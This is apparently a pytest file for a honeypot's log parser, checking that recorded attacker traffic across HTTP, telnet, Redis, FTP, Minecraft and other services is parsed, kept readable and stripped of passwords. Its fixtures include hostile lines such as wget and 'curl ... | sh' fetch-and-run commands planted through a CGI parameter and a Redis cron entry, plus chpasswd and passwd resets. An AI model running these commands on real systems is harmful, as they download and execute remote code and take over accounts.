"""What was sent to the services of the trap: read from the stored records, never with a password, bounded in time."""
import json
import time

import pytest

import trap_sent
from data_trap_useful import USEFUL

SECRET = "Taj~ne9"


def _items(service, payload):
    return trap_sent.items(service, payload)


def _one(service, payload):
    out = _items(service, payload)
    assert len(out) == 1, out
    return out[0]["kind"], out[0]["text"], dict(out[0]["fields"])


def _request(target="/", body="", method="POST", head=""):
    return f"{method} {target} HTTP/1.1\r\nHost: 192.0.2.1\r\n{head}\r\n{body}"


def test_http_method_path_query_body_and_agent():
    text = "[browser-like | ua=x] " + _request("/cgi-bin/luci?cmd=wget+http://203.0.113.9/x.sh&a=1", "a=1&b=2", head="User-Agent: scanner/1.0\r\n")
    r = _items("http", text)[0]
    assert r["text"] == "POST /cgi-bin/luci?cmd=wget+http://203.0.113.9/x.sh&a=1" and dict(r["fields"]) == {"body": "a=1&b=2"}
    assert r["agent"] == "scanner/1.0" and not r["cut"]
    r = _items("http", _request("/x", "z" * 900))[0]
    assert r["cut"] and len(dict(r["fields"])["body"]) == trap_sent.MAX_BODY
    two = _items("http", _request("/a", method="GET") + _request("/b", method="GET", head=f"Authorization: Basic {SECRET}\r\n"))
    assert [x["text"] for x in two] == ["GET /a", "GET /b"] and SECRET not in json.dumps(two)


@pytest.mark.parametrize("text", [
    _request(f"/?user=admin&password={SECRET}"), _request(f"/login?u=admin&p={SECRET}"), _request(f"/?pass%77ord={SECRET}"),
    _request(f"/?pass%2577ord={SECRET}"), _request(f"/?next=http%3A%2F%2Fh%3Fpassword%3D{SECRET}"), _request(f"/;password={SECRET};x"),
    _request(f"/api/password/{SECRET}"), _request(f"http://admin:{SECRET}@example.org/"), _request(f"/recover/north?token={SECRET}"),
    _request("/", f"username=admin&psd={SECRET}"), _request("/", f"log=admin&pwd={SECRET}&wp-submit=Log+In"), _request("/", f"user[name]=a&user[pass]={SECRET}"),
    _request("/", f"password={SECRET[:3]};{SECRET}, {SECRET}"), _request("/login", SECRET), _request("/", f"admin:{SECRET} login"),
    _request("/", '{"username": "admin", "password": "%s"}' % SECRET), _request("/", '{"password":"a\\"%s"}' % SECRET), _request("/", '{"password":"%s' % SECRET),
    _request("/", '{"method":"login","params":["admin","%s"]}' % SECRET), _request("/", '{"login":["admin","%s"]}' % SECRET),
    _request("/", '{"x":"{\\"password\\":\\"%s\\"}"}' % SECRET), _request("/", '[{"operationName":"m","query":"login(password: \\"%s\\")"}]' % SECRET),
    _request("/", "{'user':'a','password':'x %s'}" % SECRET), _request("/", 'data: {"user":"a","password":"%s="}' % SECRET),
    _request("/xmlrpc.php", f"<?xml version='1.0'?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>admin</value></param>"
             f"<param><value><string>{SECRET}</string></value></param></params></methodCall>"),
    _request("/", f'<login user="a" password="{SECRET}"/>'), _request("/", f"<user>a</user><p><![CDATA[{SECRET}]]></p>"), _request("/", f"<Password>{SECRET}"),
    _request("/", f'--x\r\nContent-Disposition: form-data; name="user"\r\n\r\nadmin\r\n--x\r\nContent-Disposition: form-data; name="p"\r\n\r\n{SECRET}\r\n--x--'),
    _request("/", head=f"Authorization: Basic {SECRET}\r\nCookie: a={SECRET}\r\nX-Api-Key: {SECRET}\r\n"),
    _request("/", head=f"User-Agent: x password={SECRET}\r\n"), f"[basic=admin:{SECRET} | ua=x] GET / HTTP/1.1\r\n\r\n",
    f"[basic=admin:{SECRET[:2]} | ua={SECRET}] GET / HTTP/1.1\r\n\r\n", f"GET /?password={SECRET}", f"GET / HTTP/1.1\nAuthorization: Bearer {SECRET}\n\n",
])
def test_http_never_with_a_password(text):
    for service in ("http", "minecraft", "telnet"):
        out = json.dumps(_items(service, text))
        assert SECRET not in out and (service != "http" or '"http"' in out), out


def test_http_attack_in_a_login_stays_to_be_seen():
    assert "wget http://203.0.113.9/x" in _one("http", _request("/login.cgi?cli=;wget http://203.0.113.9/x"))[1]
    assert _one("http", _request("/?author=1", method="GET"))[1] == "GET /?author=1"
    assert "wp.getUsersBlogs" in _one("http", _request("/xmlrpc.php", "<methodCall><methodName>wp.getUsersBlogs</methodName></methodCall>"))[2]["body"]


def test_telnet_lines_without_the_password():
    options = "\ufffd\ufffd\x01\ufffd\ufffd\x1f\ufffd\ufffd\x1f\x00P\x00\x18\ufffd\ufffd"
    text = options + f"root\r\n{SECRET}\r\nenable\r\nsystem\r\nadmin\r\n{SECRET}\r\n/bin/busybox BOTNET\r\ncat /proc/mounts; echo \u202e\r\n"
    out = _items("telnet", text)
    assert [(x["kind"], x["text"]) for x in out] == [("name", "root"), ("line", "enable"), ("line", "system"), ("line", "/bin/busybox BOTNET"),
                                                    ("line", "cat /proc/mounts; echo \u202e")]
    for hidden in (f"\r\n{SECRET}\r\n", f"\r\nroot\r\n{SECRET}\r\n", f"root\r{SECRET}", f"root\x00{SECRET}\x00", f"a\r\nb\r\n{SECRET}\r\n"):
        assert SECRET not in json.dumps(_items("telnet", hidden)), hidden


def test_redis_commands_without_the_password():
    def resp(*words):
        return "*%d\r\n" % len(words) + "".join("$%d\r\n%s\r\n" % (len(w), w) for w in words)
    cron = "\n\n*/1 * * * * curl http://203.0.113.9/x | sh\n\n"
    text = (resp("AUTH", SECRET) + resp("AUTH", "default", SECRET) + resp("HELLO", "3", "AUTH", "u", SECRET) + resp("CONFIG", "SET", "requirepass", SECRET)
            + resp("ACL", "SETUSER", "u", ">" + SECRET) + resp("SET", "x", cron) + f"INFO\r\nAUTH {SECRET}\r\nauth\r\n{SECRET}\r\nPING\r\n")
    out = [x["text"] for x in _items("redis", text)]
    assert SECRET not in json.dumps(out)
    assert out[0] == "AUTH ***" and "SET x " + cron in out and "INFO" in out
    for broken in (f"*2\r\n$4\r\nAUTH\r\n$99\r\n{SECRET}", f"*2\r\n$4\r\nAUTH\r\n{SECRET}\r\n", f"{SECRET}\r\n", f"*x\r\n{SECRET}\r\n", f"AUTH\r\n{SECRET}\r\n"):
        assert SECRET not in json.dumps(_items("redis", broken)), broken


def test_ftp_and_smtp_verbs():
    assert [x["text"] for x in _items("ftp", f"USER anonymous\r\nPASS {SECRET}\r\nPASS\r\n{SECRET}\r\nLIST /\r\n")] == ["USER anonymous", "PASS ***", "PASS", "LIST /"]
    assert [x["text"] for x in _items("smtp", f"EHLO a\r\nAUTH LOGIN\r\n{SECRET}\r\nAUTH PLAIN {SECRET}\r\n")] == ["EHLO a", "AUTH ***", "AUTH ***"]


def test_minecraft_kinds_version_and_names():
    assert _one("minecraft", "[mc=status | mc_proto=765 | mc_host=play.example.org] \x10\x00") == (
        "mc-list", "", {"version": "1.20.3–1.20.4 (765)", "host": "play.example.org"})
    kind, _, f = _one("minecraft", f"[mc=login | mc_proto=99999 | mc_host=h | mc_user=Steve | mc_next=0x03 | mc_next=0x05 login {SECRET} | mc_next=0x05 /register {SECRET} x] y")
    assert (kind, f["version"], f["player"]) == ("mc-login", "99999", "Steve") and f["sent"] == "0x03\n0x05 login ***\n0x05 /register ***"
    assert _one("minecraft", "[mc=legacy-ping] \ufffd\x01")[0] == "mc-ping"
    assert _one("minecraft", "[mc=status | mc_proto=\u0661x | mc_host=] y")[0] == "mc-list"


def test_what_belongs_to_another_service():
    for text, kind in (("\x16\x03\x01\x02", "tls"), ("GET / HTTP/1.1\r\n\r\n", "http"), ("MGLNDD_192.0.2.1_25565\n", "scan"), ("SSH-2.0-Go\r\n", "ssh"),
                       ("OPTIONS sip:nm SIP/2.0\r\n", "sip"), ("\x00\x00\x00T\ufffdSMBr\x00\x02NT LM 0.12\x00", "smb"), ("", "nothing"), ("\ufffd\x00", "other"),
                       ("\x03\x00\x00+&\ufffd\x00\x00\x00\x00\x00Cookie: mstshash=hello\r\n", "rdp")):
        for service in ("minecraft", "telnet", "redis", "ftp", "mysql", "vnc", "novy"):
            assert _one(service, text)[0] == kind, (service, text)
    assert _one("rdp", "\x03\x00\x00+&\ufffd\x00\x00\x00\x00\x00Cookie: mstshash=hello\r\n")[2] == {"name": "hello"}
    assert _one("smb", "\x00\x00\x00T\ufffdSMBr\x00\x02NT LM 0.12\x00\x02SMB 2.002\x00")[2] == {"version": "1", "dialects": "NT LM 0.12, SMB 2.002"}
    assert _one("smb", "\x00\x00\x00T\ufffdSMB@\x00")[2] == {"version": "2/3"}
    assert _one("mysql", "[mysql_user=root] \x01")[2] == {"name": "root"}


def test_hostile_records_take_no_time():
    size = 4096
    bodies = ["pass" * 1024, "://" * 1365, "<" * size, "<a" * 2048, "<a>" * 1365, '"' * size, "{" * size, '{"' * 2048, "\\" * size, "&=" * 2048, "%25" * 1365,
              "-" * size, "\r\n" * 2048, "\r\n--" * 1024, "*1\r\n" * 1024, "*9999\r\n$1\r\n" * 340, "a" * size, "a " * 2048, "\ufffd\ufffd\x1f" * 1365, "\x00" * size,
              "GET / HTTP/1.1\r\n" * 256, "://a:" * 819, "password=\\" * 400, "<![CDATA[" * 455, "auth" + "-" * 4000, "basic" + " " * 4000, "cookie" * 680, "'" * size]
    start = time.process_time()
    n = 0
    for body in bodies:
        for text in (body, _request("/login", body), _request("/" + body.replace("\r\n", ""), ""), '{"user' + body, "<user" + body, "[mc=login | mc_next=" + body + "] "):
            for service in ("http", "telnet", "redis", "ftp", "minecraft", "smb"):
                n += 1
                one = time.process_time()
                assert _items(service, text[:size])
                assert time.process_time() - one < 0.5, (service, text[:40])
    assert time.process_time() - start < n * 0.02


def _hidden_cases(s):
    login = "POST {} HTTP/1.1\r\nHost: a\r\n\r\n{}"
    f = login.format
    part = '--b\r\nContent-Disposition: form-data; name="p"\r\n\r\n' + s + "\r\n--b--"
    return [
        ("http", f("/index.php", f"u=a&p={s}")), ("http", f("/prihlaseni", f"jmeno=a&heslo={s}")), ("http", f("/acceso", f"usuario=a&contrasena={s}")),
        ("http", f("/connexion", f"nom=a&mdp={s}")), ("http", f("/login", f"username={s}&password=x")), ("http", f("/api", '{"email":"a","code":"%s"}' % s)),
        ("http", f("/rpc", '{"method":"call","params":["root","%s"]}' % s)), ("http", f"GET /cgi?u=admin&p={s} HTTP/1.1\r\n\r\n"), ("http", f("/x", part)),
        ("http", f("/a", "data=YWRtaW46" + s)), ("http", f("/s", f"<a><Usr>r</Usr><Wd>{s}</Wd></a>")), ("http", f("/s", f'<a q1="{s}"/>')), ("http", f("/x", s)),
        ("telnet", f"{s}\r\nroot\r\n"), ("telnet", f"root\r\nx\r\necho root:{s}|chpasswd\r\n"), ("telnet", f'root\r\nx\r\necho -e "{s}\\n{s}" | passwd root\r\n'),
        ("telnet", f"root\r\nx\r\ncurl -u admin:{s} http://192.0.2.9/\r\n"), ("ftp", f"USER {s}\r\n"), ("ftp", f"USER a\r\nPASS\t{s}\r\n"), ("ftp", f"SITE PSWD old {s}\r\n"),
        ("redis", f"EVAL \"redis.call('auth','{s}')\" 0\r\n"), ("redis", f"AUTH\t{s}\r\n"), ("redis", f"ECHO {s}\r\n"), ("redis", f"MIGRATE h 6379 k 0 100 AUTH {s}\r\n"),
        ("minecraft", f"[mc=login | mc_user=a | mc_next=0x03 /pin {s}] x"), ("mysql", f"GET /?u=a&p={s} HTTP/1.1\r\n\r\n"),
        ("mysql", f"[mysql_user={s}] x"), ("rdp", f"\x03\x00\x00\ufffd Cookie: mstshash={s}\r\n")]


@pytest.mark.parametrize("secret", [SECRET, "Zx~Secret9", "N0t~4~Pass"])
def test_a_password_in_a_field_nobody_knows(secret):
    for service, text in _hidden_cases(secret):
        assert secret not in json.dumps(_items(service, text)), (service, text)


def test_a_word_that_looks_like_a_password_is_hidden_everywhere():
    word = "Zx9" + "Secret"
    for service, text in [*_hidden_cases(word), ("http", _request(f"/admin/{word}/")), ("http", _request("/login", f"user=a&x=/etc/{word}")),
                          ("http", _request("/", head=f"User-Agent: login admin {word}\r\n")), ("telnet", f"root\r\nx\r\nshell\r\nsh {word}\r\n"),
                          ("smb", f"SSH-2.0-{word}\r\n")]:
        assert word not in json.dumps(_items(service, text)), (service, text)


@pytest.mark.parametrize("service,text,parts", USEFUL)
def test_attacks_stay_readable(service, text, parts):
    out = json.dumps(_items(service, text), ensure_ascii=False)
    for part in parts:
        assert part in out or json.dumps(part, ensure_ascii=False)[1:-1] in out, (part, out)
